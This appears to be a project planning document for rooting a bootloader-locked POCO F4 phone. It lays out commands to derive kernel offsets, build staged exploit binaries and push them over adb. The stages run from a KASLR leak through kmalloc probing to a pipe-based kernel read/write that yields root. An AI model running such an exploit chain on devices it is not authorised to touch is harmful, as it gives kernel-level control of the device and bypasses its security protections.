# Next-Stage Execution Plan — Remaining 3 TODOs (Cloud-Only)

> **Scope:** 8 TODOs total, 5 done @ `5edeab7`. `t6 NDK build verify` now GREEN. Remaining = **SLIDE anchor derivation + PIE S0-S3 + adb kit delivery**. (+ `t8 Linuxoid rerun` is same infra — noted §4).  
> **Constraint:** cloud-only (Codespace 8c/32GB + Actions `ubuntu-22.04`), up to 10 workers, **notify before any phone `adb` test**. This doc is **planning only — no local execution**.

---

## 0. Ground truth read (this plan derives from)

- `docs/STAGED-ADB-TEST-KIT.md` — S0-S3 spec, payloads layout, baked `BUILD_FINGERPRINT` fail-closed, success grep markers, `staged-munch.sh` template.
- `pc-tool/README.md` — `payloads/ksud+magica` auto-push to `/data/local/tmp` (reused for `munch-*`).
- `.devcontainer/devcontainer.json` — base `ubuntu-22.04`, `ANDROID_NDK_HOME=${workspace}/.android-ndk-r29`, `onCreate: bash .devcontainer/setup-ndk-r29.sh`, `postCreate: apt clang-14 gcc-aarch64-linux-gnu binutils llvm + check r29`.

Repo root for all commands: `C:/Users/athif/poco-f4-nobl-root` (`/workspaces/poco-f4-nobl-root` in Codespace).

---

## T4b — SLIDE anchor derivation via `target_extract.py` + `llvm-objdump`

### Why
`tools/munch_port/offset.h:159-161` and `ghostlock/src/targets/munch/target.h:144-155` still carry **T878U placeholders** (`SLIDE_NFULNL_LOGGER_OFF 0x31a3e70` etc.) with `#warning SLIDE_* TODO`. Must replace with munch values derived from `firmware/kernel.Image` kallsyms (135k symbols recovered @ `0xffffff8008080000`, `init_task` landmark-verified) — not guess.

Needed defines:
```
SLIDE_NFULNL_LOGGER_OFF, SLIDE_LOGGERS_0_1_OFF, SLIDE_RANDOM_BOOT_ID_DATA_OFF, SLIDE_SYSCTL_BOOTID_OFF
(+ aliases: SLIDE_NFULNL_LOGGER_IMAGE etc. via KIMAGE_TEXT_BASE)
```

### Inputs (already in repo)
- `firmware/kernel.Image` (50,628,624 B, correctly carved `boot.img[4096:+0x3048810]`, md5 `e4cdc1…`)
- Rebuilt `f4build/src/vmlinux` + `f4build/out/System.map` (from `tools/build_kernel.sh` / `build-kernel.yml`) — for `target_extract.py` string-anchor path. If not present in this Codespace, rebuild or use `shipped.elf` from `vmlinux-to-elf firmware/kernel.Image`.
- `tools/target_extract.py`, `tools/align_vmlinux.py`

### Step-by-step (Codespace, 1 worker — 10-15 min)

```sh
# 1 — Codespace create: main, 8c/32GB, just wait for onCreate+postCreate
bash .devcontainer/setup-ndk-r29.sh
ls -ld .android-ndk-r29/toolchains/llvm/prebuilt/linux-x86_64/bin/aarch64-linux-android31-clang && echo "NDK r29 OK"
llvm-objdump-14 --version | head -1; readelf --version | head -1

# 2a — If f4build artifacts missing, (re)build kernel symbols (Actions path already does this; Codespace alternative):
# WORK=$PWD/f4build bash tools/build_kernel.sh    #  ~90-180 min, produces f4build/src/vmlinux + f4build/out/System.map
# For SLIDE-only derivation you can SKIP rebuild and use recovered kallsyms instead (2b):

# 2b — Fast path: reconstruct ELF from shipped Image (no rebuild needed):
pip install -q vmlinux-to-elf 2>&1 | tail -1
vmlinux-to-elf firmware/kernel.Image shipped.elf
llvm-readelf -s shipped.elf | grep -E "nfulnl_logger|loggers|boot_id|sysctl" | head -n 40  # direct SLIDE candidates
nm shipped.elf | grep -E "nfulnl_logger|boot_id" | head

# 3 — String-anchor table (for target_extract.py DATA path):
python3 tools/align_vmlinux.py f4build/src/vmlinux firmware/kernel.Image
# -> writes ./anchors.tsv (cols: vmlinux_file_off  image_file_off  string) + prints median delta
cat anchors.tsv | head
wc -l anchors.tsv

# 4 — Full extraction (DATA via anchors + TEXT via __ex_table trick):
python3 tools/target_extract.py f4build/src/vmlinux firmware/kernel.Image anchors.tsv f4build/out/System.map 2>&1 | tee target_extract.log
# Expected sections in log:
#   == DATA ==  (init_task, kmalloc_caches, security_hook_heads, selinux_state, etc. with off=va+med)
#   == TEXT (extable-interpolated) == (prepare_kernel_cred, do_futex, core_sys_select, etc.)
#   == extable delta curve (sampled) ==
grep -E "DATA|TEXT|extable|SLIDE|nfulnl|boot_id|init_task" target_extract.log | head -n 80

# 5 — Independent llvm-objdump verification (do NOT trust one method alone):
# 5a strings hit:
strings -a -t x firmware/kernel.Image | grep -E "nfulnl|boot_id|random" | head -n 20
strings -a shipped.elf | grep -E "nfulnl|boot_id" | head

# 5b disasm ADRP references (find image file offsets that load the SLIDE data):
llvm-objdump-14 -d firmware/kernel.Image --no-show-raw-insn 2>&1 | head -n 20   # will fail: raw Image not ELF — use shipped.elf:
llvm-objdump-14 -d shipped.elf --no-show-raw-insn | grep -B2 -A2 "boot_id" | head -n 60
# Better: search ADRP to the data VA neighborhood:
llvm-objdump-14 -d shipped.elf | grep -n "adrp.*#0x" | head
# Cross-check computed SLIDE_*_OFF vs nm VA minus KIMAGE_TEXT_BASE (0xffffff8008080000):
python3 -c "
import subprocess, re
KBASE=0xffffff8008080000
syms={}
for l in subprocess.check_output(['nm','shipped.elf'],text=True).splitlines():
    a,t,n=l.split()[:3]
    if n in ('nfulnl_logger','boot_id','sysctl_bootid','init_task'):
        print(n, hex(int(a,16)), hex(int(a,16)-KBASE))
"

# 6 — Patch headers (single commit):
# Edit tools/munch_port/offset.h: replace the 6 SLIDE_*_OFF placeholders (currently T878U values + #warning) with derived values
# Mirror same values into ghostlock/src/targets/munch/target.h (they are duplicated; keep in sync)
# Remove #warning line once real values land.
# Example patch shape (values illustrative — replace with measured):
#   #define SLIDE_NFULNL_LOGGER_OFF       0x2xxxxxxULL
#   #define SLIDE_LOGGERS_0_1_OFF         0x2xxxxxxULL
#   #define SLIDE_RANDOM_BOOT_ID_DATA_OFF 0x2xxxxxxULL
#   #define SLIDE_SYSCTL_BOOTID_OFF       0x3xxxxxxULL
```

### Expected output files (worker must upload as Codespace/Actions artifacts)
- `anchors.tsv` (if regenerated)
- `target_extract.log` (DATA/TEXT/delta curve)
- `shipped.elf` (optional, 40-60 MB)
- **Patched** `tools/munch_port/offset.h` + `ghostlock/src/targets/munch/target.h` (no `#warning`, 4 OFFs replaced)
- `slide_anchors.txt` (one-liner summary: `SLIDE_NFULNL_LOGGER_OFF=0x… LOGGERS_0_1=0x… BOOT_ID_DATA=0x… SYSCTL_BOOTID=0x…`)

### Stop condition before phone test
- `target_extract.log` shows `init_task` landmark `swapper` candidate match within `0x4000` of `va+med` **and** `SLIDE_*` DATA entries have `spread < 0x200` and `n >= 5` anchors.
- `llvm-readelf -s shipped.elf` standalone extraction **agrees within ±0x1000** with `target_extract.py` OFFs (delta between two methods).
- `ghostlock/src/targets/munch/target.h` and `tools/munch_port/offset.h` OFFs identical.
- **STOP — do not `adb push` anything.** Notify user with `slide_anchors.txt` + `target_extract.log` diff for review.

---

## T6+ — PIE executable for S0-S3 (munch-dry / slide / ks-probe / full)

### Why
`ghostlock/Makefile` currently only builds `build/munch/bin/preload.so` (shared lib). Staged kit (`docs/STAGED-ADB-TEST-KIT.md §1`) needs **4 standalone PIE executables** in `pc-tool/payloads/` with baked `BUILD_FINGERPRINT`, runnable via `adb shell /data/local/tmp/munch-* --dry/--slide-only/--ks-probe/(full)`.

### Toolchain (from .devcontainer)
- NDK r29 at `.android-ndk-r29/toolchains/llvm/prebuilt/linux-x86_64/bin/aarch64-linux-android31-clang` (also `aarch64-linux-android28-clang` for API 28 compat; workflow uses API 31 — use 31).
- Flags per STAGED-ADB-TEST-KIT.md §1 + Makefile: `-fPIE -pie -O2 -Isrc -include src/targets/munch/target.h -DBUILD_FINGERPRINT="\"$FP\""`

### Step-by-step (Codespace 1-4 workers in parallel, ~3 min; plus Actions CI)

```sh
# 0 — Ensure SLIDE anchors landed (T4b) or use placeholders with #warning — build will warn but still link.
make -C ghostlock check-tools API=31 PROJECT=munch
make -C ghostlock info API=31 PROJECT=munch | head -n 20

# 1 — Existing preload still builds (regression guard):
make -C ghostlock preload API=31 PROJECT=munch
file ghostlock/build/munch/bin/preload.so | grep -qi aarch64 && echo "preload.so aarch64 OK"
sha256sum ghostlock/build/munch/bin/preload.so

# 2 — Build 4 PIEs (single binary with argv dispatch is also valid; spec allows per-stage -D or flag dispatch).
# Pick ONE real fingerprint first (do not guess) — in Codespace without phone, use placeholder then rebuild later:
FP="POCO/munch_global/munch:14/UKQ1.240116.001/V816.0.12.0.ULMMIXM:user/release-keys"  # replace with `adb shell getprop ro.build.fingerprint` before phone test

# EITHER manual clang per STAGED-ADB-TEST-KIT.md §1 (works without Makefile change):
NDK=.android-ndk-r29/toolchains/llvm/prebuilt/linux-x86_64/bin
CC=$NDK/aarch64-linux-android31-clang
SRCS="src/standalone.c src/main.c src/slide.c src/fops.c src/pipe.c src/root.c src/util.c"
# Note: ghostlock/src/targets/munch/*.c picked via Makefile pick_src; standalone build lists src/*.c explicitly and -Isrc handles offset.h
$CC -fPIE -pie -O2 -Isrc -Ighostlock/src -include ghostlock/src/targets/munch/target.h -DBUILD_FINGERPRINT="\"$FP\"" ghostlock/src/standalone.c ghostlock/src/main.c ghostlock/src/slide.c ghostlock/src/fops.c ghostlock/src/pipe.c ghostlock/src/root.c ghostlock/src/util.c -o /tmp/munch-dry -pthread
# Same core, different flag semantics — copy or rebuild with -DSTAGE_* if you add compile-time switches:
cp /tmp/munch-dry /tmp/munch-slide
cp /tmp/munch-dry /tmp/munch-ks-probe
cp /tmp/munch-dry /tmp/munch-full
# OR if you implement argv dispatch (one binary, flag decides stage), the 4 files are identical — still copy as 4 names.

# Preferred long-term: add Makefile target (do in same PR):
#   executable: $(OUTDIR)/munch-dry $(OUTDIR)/munch-slide $(OUTDIR)/munch-ks-probe $(OUTDIR)/munch-full
#   $(OUTDIR)/munch-%: $(CORE_SRCS) src/standalone.c | $(OUTDIR)
#       $(TARGET_CC) $(PIE_CFLAGS) $(WARN_CFLAGS) $(TARGET_CFLAGS) -DBUILD_FINGERPRINT="\"$(FP)\"" $^ -o $@ -pthread
# Then:  FP="$FP" make -C ghostlock executable API=31 PROJECT=munch

# 3 — Validate ELF:
for f in /tmp/munch-dry /tmp/munch-slide /tmp/munch-ks-probe /tmp/munch-full; do
  echo "== $f =="; file "$f"; readelf -h "$f" | grep -E "Type|Machine"; readelf -d "$f" | head
done
# Must be: ELF 64-bit LSB pie executable, ARM aarch64, Type: DYN (Shared object file) — PIE
# Must NOT be: statically linked or x86_64

# 4 — Stage into payloads (repo convention):
mkdir -p pc-tool/payloads
cp /tmp/munch-dry pc-tool/payloads/munch-dry
cp /tmp/munch-slide pc-tool/payloads/munch-slide
cp /tmp/munch-ks-probe pc-tool/payloads/munch-ks-probe
cp /tmp/munch-full pc-tool/payloads/munch-full
chmod 644 pc-tool/payloads/munch-*
sha256sum pc-tool/payloads/munch-* | tee pc-tool/payloads/SHA256SUMS
cat pc-tool/payloads/SHA256SUMS
ls -lh pc-tool/payloads/

# 5 — Actions CI (add to .github/workflows/build-munch-poc.yml, parallel to existing poc job):
# - name: Build staged PIEs (S0-S3)
#   env: { ANDROID_NDK_HOME: ${{ steps.setup-ndk.outputs.ndk-path }}, FP: "unknown" }
#   run: |
#     make -C ghostlock executable API=31 PROJECT=munch FP="$FP"  # or manual $CC line above
#     sha256sum ghostlock/build/munch/bin/munch-* | tee SHA256SUMS
# - name: Upload staged kit artifact
#   uses: actions/upload-artifact@v4
#   with: { name: munch-staged-pies, path: "pc-tool/payloads/munch-*", retention-days: 30 }
```

### Expected output files
- `ghostlock/build/munch/bin/preload.so` (existing)
- `pc-tool/payloads/munch-dry` (PIE, ~100-400 KB, `--dry` handler)
- `pc-tool/payloads/munch-slide` (PIE, `--slide-only`)
- `pc-tool/payloads/munch-ks-probe` (PIE, `--ks-probe`)
- `pc-tool/payloads/munch-full` (PIE, full route, no flag)
- `pc-tool/payloads/SHA256SUMS` + `pc-tool/payloads/README.md` already documents S0→S3 order

### Stop condition before phone test
- `file pc-tool/payloads/munch-*` all report `aarch64` + `pie executable` (or `shared object, pie`).
- `sha256sum` recorded; re-running `make` is idempotent.
- Binaries contain baked `BUILD_FINGERPRINT` string: `strings pc-tool/payloads/munch-dry | grep -F "$FP"` must hit (if FP was placeholder `"unknown"`, note that rebuild with real `getprop` FP is required before phone test — fail-closed gate will abort with `fingerprint-mismatch` otherwise).
- **STOP — do NOT `adb push` / `adb shell`**. Notify user with `SHA256SUMS` + `file` output; ask for real `ro.build.fingerprint` to rebake if needed.

---

## T7 — adb kit delivery (S0→S3 staged, fail-closed)

### Why
Deliver the staged kit so a tester can run S0 dry → S1 slide → S2 ks-probe → S3 full **in strict order, stop on first non-success**, with fingerprint gate aborts doing **zero kernel writes**. Reuses `pc-tool/payloads/` auto-push convention (already pushed for `ksud/magica` in `pc-tool/rootmypoco.py:22-23`) so `pc-tool/run.bat` needs no change.

### Payloads layout (extends `pc-tool/README.md §Payloads`)
```
pc-tool/
  run.bat                 # unchanged (fastboot injection + KernelSU Jailbreak)
  payloads/
    .gitkeep              # today
    README.md             # S0→S3 order (already created)
    SHA256SUMS            # from T6+
    munch-dry             # S0 PIE --dry
    munch-slide           # S1 PIE --slide-only
    munch-ks-probe        # S2 PIE --ks-probe
    munch-full            # S3 PIE full LAST
    # existing doc reserves ksud+magica here later
```

### Step-by-step (Codespace bundle + host preflight — still cloud, no phone until notified)

```sh
# 1 — Bundle verify (Codespace, no device needed):
ls -lh pc-tool/payloads/
cat pc-tool/payloads/README.md
sha256sum -c pc-tool/payloads/SHA256SUMS
for f in pc-tool/payloads/munch-*; do file "$f" | grep -q aarch64 && echo "$f OK" || echo "$f BAD"; done
# Ensure run.bat still works (payloads/munch-* are just extra files; rootmypoco.py auto-pushes any payloads/* present):
grep -n "payloads" pc-tool/rootmypoco.py | head

# 2 — Host preflight script (run BEFORE any stage — from STAGED-ADB-TEST-KIT.md §2):
adb shell getprop ro.build.fingerprint           # record & compare to baked BUILD_FINGERPRINT
adb shell getprop ro.product.model               # expect 22021211RG
adb shell getprop ro.build.version.incremental   # V816.0.12.0.ULMMIXM
adb shell uname -r                               # 4.19.157-perf-g1f9b135a6fcc
adb shell getenforce; adb shell cat /proc/self/attr/current
adb shell ls -l /data/local/tmp

# 3 — Per-stage adb (ONLY after user explicitly says YES — each stage is a separate worker allowed):
# S0 dry — no-write word-overlap proof:
adb push pc-tool/payloads/munch-dry /data/local/tmp/munch-dry && adb shell chmod 755 /data/local/tmp/munch-dry && adb shell /data/local/tmp/munch-dry --dry 2>&1 | tee munch-dry.log
grep -q "dry-ok.*waiter_word=15" munch-dry.log && grep -q "overlap-ok.*words=21,22,23" munch-dry.log && echo "S0 PASS" || echo "S0 FAIL"
grep -q "fingerprint-mismatch.*aborting no-write" munch-dry.log && echo "FAIL-CLOSED exit 2"

# S1 slide — leak-only boot_id oracle (fork+pipe, 20 attempts):
adb push pc-tool/payloads/munch-slide /data/local/tmp/munch-slide && adb shell chmod 755 /data/local/tmp/munch-slide && adb shell /data/local/tmp/munch-slide --slide-only 2>&1 | tee munch-slide.log
grep -q "slide-kaslr-ok.*base=0xffffff" munch-slide.log && grep -q "boot_id-derived_stext" munch-slide.log && echo "S1 PASS"

# S2 ks-probe — 1-D kmalloc_caches[52] dump + pipe cache gate (reads only):
adb push pc-tool/payloads/munch-ks-probe /data/local/tmp/munch-ks-probe && adb shell chmod 755 /data/local/tmp/munch-ks-probe && adb shell /data/local/tmp/munch-ks-probe --ks-probe 2>&1 | tee munch-ks-probe.log
grep -q "ks-probe-ok" munch-ks-probe.log && grep -q "pipe_cache_gate_ok=1" munch-ks-probe.log && echo "S2 PASS"

# S3 full — LAST, may panic/reboot (explicit YES):
adb push pc-tool/payloads/munch-full /data/local/tmp/munch-full && adb shell chmod 755 /data/local/tmp/munch-full
echo "FULL is destructive. Type YES to continue:"; read ans; [ "$ans" = "YES" ] || exit 0
adb shell 'getprop ro.build.fingerprint; uname -r; /data/local/tmp/munch-full 2>&1' | tee munch-full.log
adb shell dmesg | tail -n 200 > dmesg-munch-full.log  # if still alive; else adb wait-for-device; adb shell dmesg
grep -q "pipe physrw.*done=1.*root=1" munch-full.log && grep -q "write_ok=1" munch-full.log && echo "S3 PASS — uid 0" || echo "S3 FAIL"
adb shell su -c "id; getenforce" 2>&1 | tee root-check.log

# 4 — Orchestration (copy-paste from STAGED-ADB-TEST-KIT.md §4 — staged-munch.sh):
# Loops dry→slide→ks-probe→full, stops on first non-PASS, prompts YES before full.
# After each stage, append PORTING-F4.md log line per §6.

# 5 — Parallel workers: S0/S1/S2 bundle can be built in parallel (10 workers allowed), but
#     ON-DEVICE execution is SERIAL (S0 then S1 then S2 then S3) and requires human YES between stages.
```

### Expected output files (host side, after phone test)
- `munch-dry.log` (must contain `build config label=munch_22021211RG_ULMMIXM` + `dry-ok waiter_word=15 shift=15 words=21,22,23 res_out=1,2,3 pselect_nfds=320`)
- `munch-slide.log` (`slide boot_id-derived_stext` + `slide-kaslr-ok base=0xffffff8008080000+ slide=0x…` + `value=0x…`)
- `munch-ks-probe.log` (`kmalloc_normal_2k_cache=0xffffff…` + `kmalloc_cgroup_2k_cache=0x…` + `pipe_cache_gate_ok=1 slot_hit=…`)
- `munch-full.log` (`pipe physrw done=1 root=1 kaslr=1 read_ok=1 write_ok=1`)
- `dmesg-munch-full.log` (if S3)
- `docs/PORTING-F4.md` appended with 4 log lines per staged kit §6

### Stop condition before phone test (hard gates)
- Payloads bundle exists with `aarch64 PIE` + matching `SHA256SUMS`, `pc-tool/payloads/README.md` present.
- `BUILD_FINGERPRINT` in each PIE equals the tester's `adb shell getprop ro.build.fingerprint` — otherwise stage must abort with `fingerprint-mismatch expected=… got=… aborting no-write` + `exit 2` and **zero futex/pselect/configfs syscalls beyond startup** (fail-closed, per STAGED-ADB-TEST-KIT.md §3 tables).
- No `adb push`/`adb shell <munch-*>` has been executed in cloud. **Notify user now** with bundle `SHA256SUMS` + `file` + `strings|grep FP` and ask: "Fingerprint is X — rebake? Type YES to start S0 on device."
- S3 `munch-full` is never auto-run; requires second explicit `YES` after S0-S2 PASS.

---

## 4. Optional T8 — Linuxoid rerun (same infra)

`Mi8E5-Unlocker` and `Poc-Analysis/generate_target.py` are docs-only refs; rerun is just `git log` + doc update. Run in same Codespace after T4b/T6+ land, 1 worker, no device.

---

## Worker allocation (≤10)

| Workers | Task |
|---|---|
| 1 | T4b Codespace: anchors + target_extract + llvm check |
| 2-5 | T6+: 4 PIEs in parallel (or 1 builder + 3 verifiers) |
| 6 | Actions: patch `build-munch-poc.yml` to emit `munch-staged-pies` artifact |
| 7 | T7 bundle: `pc-tool/payloads/` README+SHA256SUMS + `staged-munch.sh` |
| 8 | Docs: append `PORTING-F4.md` template + `pc-tool/payloads/README.md` check |
| 9-10 | Reserve for `build-kernel.yml` rerun if `f4build` missing |

## Final notify template (copy before any `adb shell`)

> Bundled `pc-tool/payloads/munch-{dry,slide,ks-probe,full}` — aarch64 PIE, SHA256: … Fingerprint baked: `POCO/.../V816.0.12.0.ULMMIXM:user/release-keys` (strings verified). `target_extract` SLIDE anchors: `N=… L=… B=… S=…` (log attached). **No device writes done.** Reply `YES S0` to push dry only, or `FP=<your getprop>` to rebake first. S3 full will ask a second YES.

